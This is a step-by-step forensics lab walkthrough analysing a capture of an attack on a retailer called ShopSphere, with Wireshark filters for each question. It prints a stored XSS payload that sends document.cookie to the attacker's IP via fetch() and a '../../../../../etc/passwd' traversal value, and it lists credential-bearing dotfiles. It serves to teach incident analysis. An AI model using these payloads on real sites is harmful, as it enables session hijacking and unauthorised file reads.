# RetailBreach — Full Step-by-Step Walkthrough (with reasoning)

Scenario: ShopSphere (online retailer) sees late-night admin logins and customer complaints about account anomalies. You have one PCAP (`RetailBreach.pcap`). 
---

## Q1 — Finding the attacker's IP address

### The problem
You have a PCAP with multiple IPs talking to each other. Nothing is labeled "attacker." You have to infer it from behavior.

### Approach A — Endpoint overview (Official write-up's method)
**Why start here:** before you filter for anything specific, you don't yet know what "specific" looks like. Statistics → Endpoints gives you the full cast of characters (every unique IP seen in the capture) without pre-judging what matters. This is the forensics equivalent of establishing scope before you start pulling threads.

**Steps:**
1. Wireshark → `Statistics` → `Endpoints`.
2. You get a list of every IP address, with columns for packet count and byte count.
3. In this capture, exactly three IPs show up: `73.124.17.52`, `111.224.180.128`, `135.143.142.5`.
4. Three IPs, and the scenario tells you there's a server, an attacker, and (implicitly) legitimate users/admins. That's a very small search space.
5. To figure out *which* IP is the server: filter on HTTP traffic and look at who's *responding* to requests (servers respond, they don't usually initiate). `73.124.17.52` shows up issuing HTTP responses → that's ShopSphere's server.
6. By elimination, `111.224.180.128` is either the attacker or a legitimate customer. The next clue is volume.

**Why volume matters (this is where Approach A and Approach C connect):** A human browsing a website generates a request roughly every few seconds — page loads, clicks, maybe a form submit. A script doing directory brute-forcing fires off hundreds or thousands of requests in a very short window, because it's iterating a wordlist with no human pauses. When you check packet counts per IP, `111.224.180.128` will dwarf a normal user's IP by orders of magnitude (in this capture: ~14,500 packets vs ~180 for the legitimate admin). That disparity alone is a strong behavioral signature of automated tooling — you don't even need to read a single payload to suspect this IP.

### Approach B — Reasoning backward from the scenario text 
**Why this is a smarter shortcut once you understand the scenario:** the lab description isn't just flavor text — CyberDefenders scenario usually seed the answer's *shape* in the narrative. It mentions admin login anomalies, and you're told you're investigating a Linux-hosted web platform. If you know Linux, you know `/etc/passwd` is the canonical "attacker got local file read" target — it's a low-value but universally-attempted read because it's always in the same place and its presence (or a permission error) confirms the vulnerability.

**Steps:**
1. Filter: `_ws.col.info contains "passwd"`. This searches Wireshark's Info column (not the raw payload) for any packet whose summarized description mentions "passwd" — this will catch HTTP requests with `passwd` in the URI.
2. Exactly one source IP shows up making these requests. That's your attacker, immediately, no elimination process needed.

**Why `contains` and not `==`:** you don't know in advance whether the file is requested as `/etc/passwd`, `../../../etc/passwd`, or some other path-traversal depth. An exact-match filter risks missing the real packet because of a formatting assumption. `contains` is deliberately loose so you don't filter out the answer before you've seen it.

### Which approach is "better"?
Approach A teaches you the general workflow (useful when a scenario gives you no textual hints). Approach B is faster *only* because it exploits scenario-specific knowledge. In a real incident (no neat scenario paragraph to reverse-engineer), you'd default to Approach A: endpoints → conversations → volume anomalies → confirm role by protocol behavior.

---

## Q2 — Identifying the directory brute-forcing tool

### The underlying concept
Directory brute-forcing (aka directory busting/enumeration) is an attacker throwing a wordlist of common file/folder names at a web server and watching which ones return `200 OK` instead of `404`. It's reconnaissance — the goal is discovering hidden admin panels, config files, backup files, or anything not linked from the visible site.

### Why the User-Agent header is the tell
Browsers identify themselves with a standardized-looking string (`Mozilla/5.0 (...) Chrome/...`) because decades of web compatibility hacks made that the norm — even non-Chrome browsers spoof "Mozilla" for legacy reasons. Command-line security tools usually don't bother maintaining that fiction. They just self-identify honestly (or don't set a User-Agent at all), because the tool author has no reason to blend in during a legitimate pentest. This makes User-Agent inspection one of the highest signal-to-effort ratios in web log/traffic analysis.

### Steps
1. Filter attacker traffic only: `ip.src == 111.224.180.128 and http`.
2. You'll see a long, repetitive series of GET requests to different short paths — this pattern (many requests, short intervals, systematically varying only the path) is itself a secondary confirmation of brute-forcing behavior, independent of the tool's identity.
3. Right-click any one request → `Follow` → `HTTP Stream`. This reconstructs the full request/response as a readable stream instead of a single packet's raw bytes.
4. In the request headers, `User-Agent: gobuster/3.6` is sitting in plain text.
5. **Bonus depth:** look at *what paths* were being requested, not just the tool name. In this capture the wordlist includes things like `.git/HEAD`, `.bash_history`, `.htpasswd`, `.mysql_history`, `.bashrc` — these aren't random; they're specifically dotfiles that commonly leak credentials, shell history, or version-control metadata. Recognizing the wordlist's *intent* (credential/config discovery, not just "find pages") tells you what the attacker was hoping to find before they pivoted to XSS.

---

## Q3 — Finding the XSS payload

### The underlying concept
Cross-Site Scripting means an attacker gets their own JavaScript to execute in another user's browser, in the security context of the vulnerable site. This matters because JS running "as" the site can read cookies, make authenticated requests, modify the DOM — anything the legitimate page's script could do.

### Why filter for POST + "script" specifically
GET requests are how you *view* pages; POST requests are how you *submit data* (like a review form). Since XSS injection requires getting your payload stored somewhere the server will later serve back to victims, the injection itself almost always happens via a POST (or occasionally a URL parameter for reflected XSS, but this scenario has a reviews form — persistence implies POST). Narrowing to POST filters out the noise of the brute-force GETs entirely.

Searching for the literal string `script` inside the request body isn't foolproof (attackers can obfuscate this with things like `<img onerror=...>` or `javascript:` URIs to dodge naive filters), but it's the correct first attempt because it's the most common, least effort payload shape, and it's what this attacker actually used.

### Steps
1. Filter: `ip.src==111.224.180.128 and http.request.method == POST and frame contains "script"`.
2. One result: a POST to `/reviews.php`.
3. Follow the HTTP stream. The payload in the POST body is URL-encoded (spaces as `%20`, angle brackets as `%3C`/`%3E`, etc.) because it's being submitted as form data, and form data gets URL-encoded by the browser (or in this case, by the attacker's script mimicking form submission).
4. Paste the encoded string into CyberChef, apply the `URL Decode` recipe. This reverses the percent-encoding back to readable characters.
5. Decoded payload: a `<script>` tag that calls `fetch()` against the attacker's own IP, appending `document.cookie` to the URL.

### Why this payload works — the mechanism, in full
- `document.cookie` is a JavaScript property that returns every cookie associated with the current page's origin, as a single string, in the visitor's browser — this executes in *their* browser, with *their* session's actual cookie values.
- `fetch('http://111.224.180.128/' + document.cookie)` builds a URL where the cookie value becomes a query string / path suffix, then makes an outbound HTTP GET to the attacker's server.
- The attacker doesn't need the victim to click a link or do anything except *view* the page containing the stored payload — because the script executes automatically as part of page render.
- Because this payload was submitted once and stored in the database (as a "review"), it fires against *every future visitor* to that reviews page, not just one crafted, one-time link. This is what makes it **Stored XSS** rather than **Reflected XSS** — reflected XSS requires the victim to click a malicious link where the payload lives in the URL itself; stored XSS persists server-side and needs no victim interaction beyond normal browsing. This distinction matters operationally: reflected XSS is fixed by encoding output on that one endpoint; stored XSS means anything ever saved to that field needs to be purged/re-sanitized, because the poison is already sitting in the database.

---

## Q4 — Timestamp of the admin's compromised visit (the hard one)

### Why this question is harder than the others
You're not looking for a value that's sitting in a payload — you need a precise moment in time, and Wireshark's own UI doesn't always hand you exactly the number you think it does.

### Step 1 — Isolate the right packets
Filter: `http.request.method == GET and http.request.uri contains "reviews.php" and ip.src != 111.224.180.128`.

**Why exclude the attacker's IP:** the attacker also hits `/reviews.php` (to submit their payload via POST, and possibly to view it). You only care about *other* visitors to that page — specifically, whoever ends up being "the admin," since the scenario's whole premise is anomalous *admin* logins.

This returns exactly two hits — frame 61 and frame 10106.

### Step 2 — Figure out which of the two matters
You already know (from Q3) that the malicious POST landed around frame 10058ish (i.e., appears earlier in packet-number order than 10106, but after frame 61). Packet numbers in a capture are sequential in time order, so:
- Frame 61 happened *before* the injection → this is a "safe" visit, payload wasn't there yet.
- Frame 10106 happened *after* the injection → this is the visit where the stored payload was live and would have executed in the visitor's browser.

Frame 10106 is your target packet.

### Step 3 — Getting the actual timestamp 

**Method 1 (simplest, official write-up):** Click on frame 10106 in the packet list. Look at the packet detail pane (bottom-left in default layout) → expand the `Frame` section → there's a field for arrival time, already computed and formatted for you in UTC. Read it directly. Done.

**Why this sometimes isn't good enough to rely on exclusively:** it works here because Wireshark computed the absolute UTC time for you from the capture's embedded timestamps. But you should understand *why* that number is trustworthy, because not every tool or export will hand you a pre-computed absolute timestamp — sometimes you only get a relative offset.

**Method 2 :**
1. When you follow the HTTP stream for frame 10106, the timestamp visible *inside the stream text* is misleading — that's typically a `Date:` header from the server's HTTP *response*, which reflects when the server generated the response, not when the client's request packet actually arrived on the wire. These can differ by processing time, and more importantly, relying on an application-layer header instead of the actual packet capture timestamp is methodologically weaker — the header is server-reported data, not what your own capture directly observed.
2. Instead, look at the `Time` column value for the request packet in the main Wireshark packet list — this defaults to seconds-since-capture-start (relative time), e.g. `1178.992083`.
3. Go to `Statistics` → `Capture File Properties` (or Ctrl+Alt+Shift+C) to find the capture's actual start time — e.g., `2024-03-29 11:50:11`.
4. Add the relative offset (1178.992083 seconds ≈ 19 minutes, 39 seconds) to the start time to get the packet's real-world timestamp.
5. Round to the nearest whole second per the question's requested format.

**Why bother with this harder method if Method 1 gives the same answer?** Because Method 1 depends on Wireshark's GUI doing timestamp math for you — a convenience specific to that tool. If you're ever handed a raw Zeek/Bro log, a JSON export of packet metadata, or working from `tshark` output on the command line without the GUI, you often only get relative offsets or epoch timestamps without a friendly "arrival time in UTC" field pre-rendered. Knowing how to reconstruct an absolute timestamp from a start-time-plus-offset is the transferable skill; clicking a field in a GUI is not.

**Method 3:** Rather than treating this as an isolated fact to extract, this method places it inside a full reconstructed timeline — injection at 12:08:47 UTC, admin visit at 12:09 UTC — and highlights the ~72-second gap between the two as "the window of compromise." This isn't a different *technical* method for getting the timestamp (it still requires either Method 1 or 2 underneath), but it's a different way of *using* the number once you have it: for an incident report, the isolated timestamp answers the CTF question, but the gap-length is what a defender would actually care about (how fast did the exploit fire relative to injection — could a WAF or CSP have had time to catch it?).

---

## Q5 — The stolen session token

### Why this one is "easy" once you have Q4
The XSS payload's entire purpose was to exfiltrate `document.cookie` to the attacker's server. The admin's visit (frame 10106) is the exact HTTP request where that cookie value is transmitted, sitting in the URL/path of the outbound `fetch()` request captured in that stream.

### Steps
1. Select packet 10106 (or the immediately following request generated by the fired script 
2. Follow the HTTP Stream.
3. The session cookie value (`PHPSESSID=lqkctf24s9h9lg67teu8uevn3q`) appears directly in the request the victim's browser sent to the attacker's server — because that's literally what the malicious script constructed.

### Why NetworkMiner adds value here 
NetworkMiner doesn't just let you manually follow streams — it has a purpose-built `Credentials` tab that automatically parses out anything resembling authentication material (cookies, HTTP Basic Auth headers, form logins) across the *entire* capture, and correlates them by client and timestamp. Doing this surfaced something a manual stream-by-stream Wireshark approach could easily miss entirely: at `11:52 UTC`, the admin's actual username and password (`admin` / `password123`) were transmitted in cleartext over HTTP — a completely separate vulnerability (no TLS) from the XSS chain. If you're only following the one stream the question is pointing you to, you'd never stumble onto this. Purpose-built credential-extraction tools exist precisely because manual stream-following is exhaustive but not comprehensive — you only find what you thought to look for.

**Why this matters for real IR work (not just the CTF answer):** the CTF only asks for the XSS-stolen token, but a real incident report has to note *every* exposed credential, because remediation is different for each: the XSS token needs session invalidation + CSP/input sanitization; the plaintext password needs a forced password reset + HTTPS enforcement regardless of whether the XSS had ever happened.

---

## Q6 — The exploited script (log_viewer.php)

### The logic chain
You now have the stolen token. The next question is: what did the attacker *do* with it? Answer: reuse it to impersonate the admin in subsequent requests.

### Steps
1. Filter for attacker traffic *after* the token was stolen: `ip.src==111.224.180.128 and http and frame.number > 10106`.
2. **Why `frame.number > 10106` specifically:** this excludes everything the attacker did *before* they had the admin's token (recon, brute-forcing) — you're now only interested in the "using stolen credentials" phase of the attack. Filtering by frame number as a time-boundary is a clean way to segment attack phases when you already know a key pivot point.
3. Only a handful of requests remain. The last three all target `/admin/log_viewer.php` — a page the attacker could only reach with a privileged (admin) session, which is exactly what the stolen cookie now grants.
4. **Why `log_viewer.php` specifically stands out:** the requests aren't identical — the attacker first calls it with `?file=error.log`, a plausible, legitimate-looking filename. Only in the final request does the `file` parameter change to a path-traversal string. This two-step pattern (probe with a benign value, then escalate) suggests deliberate testing of how the parameter is handled before committing to the exploit attempt — a small but telling detail about attacker methodology, not just "which script is vulnerable."

### Why this script is vulnerable at all
A script named `log_viewer.php` that accepts a `file` parameter is almost certainly doing something like `readfile($_GET['file'])` or `include($_GET['file'])` server-side without validating that the requested path stays inside an intended logs directory. Any script that takes user input and feeds it directly into a filesystem read function is a **Local File Inclusion (LFI)** candidate — the vulnerability class name for "the app will read whatever file path you hand it."

---

## Q7 — The path traversal payload

### Steps
Same request stream as Q6 — the final `file` parameter value:
`file=../../../../../etc/passwd`

### Why this specific payload works — the mechanism
`../` means "go up one directory level" in a filesystem path. The web application's files live somewhere nested — commonly something like `/var/www/html/admin/`. Each `../` climbs one level:

- `/var/www/html/admin/` → one `../` → `/var/www/html/`
- → two `../` → `/var/www/`
- → three `../` → `/var/`
- → four `../` → `/`
- → five `../` reaches filesystem root, and anything beyond that just stays at root (extra `../` past root is harmless, which is why attackers often pad with more than strictly necessary — they don't need to know the exact nesting depth in advance).

Once at root, appending `etc/passwd` reads the Linux system file that lists every local user account (usernames, UID/GID, home directory, shell) — not password hashes on modern systems (those live in `/etc/shadow`, which is root-only readable), but it's a classic, low-risk-to-attempt proof of arbitrary file read, and a stepping stone: if `/etc/passwd` is readable, an attacker knows the vulnerability is real and will typically pivot to targeting more sensitive files (app config files with DB credentials, `.env` files, SSH keys) next.

**Why the vulnerability wasn't stopped:** the underlying flaw is that `log_viewer.php` never validated the `file` parameter against an allow-list of legitimate log filenames, and never resolved the final path to confirm it stays inside the intended logs directory (e.g., via PHP's `realpath()` and a prefix check). Any user-controllable string that reaches a filesystem function unvalidated is exploitable this way, regardless of how many `../` an attacker needs — five was just what worked for this particular directory depth.

---

## Full attack chain, tied together

1. **Recon (Gobuster):** attacker enumerates hidden paths/files, discovers `reviews.php` accepts submissions and `log_viewer.php` exists as an admin tool.
2. **Injection (Stored XSS):** attacker submits a `<script>` payload as a "review," which gets saved server-side — poisoning that page for every future viewer.
3. **Trigger (admin visits):** ~72 seconds after injection, the admin loads the reviews page in the normal course of their job. The stored script executes in their browser, silently exfiltrating their session cookie to the attacker's server.
4. **Session hijack:** attacker reuses that stolen cookie from their own IP, impersonating the admin without ever knowing their password (though it turns out that leaked separately over plaintext HTTP anyway).
5. **LFI / path traversal:** using admin-level access to `log_viewer.php`, the attacker escalates from viewing legitimate logs to reading `/etc/passwd`, confirming arbitrary file read on the server.

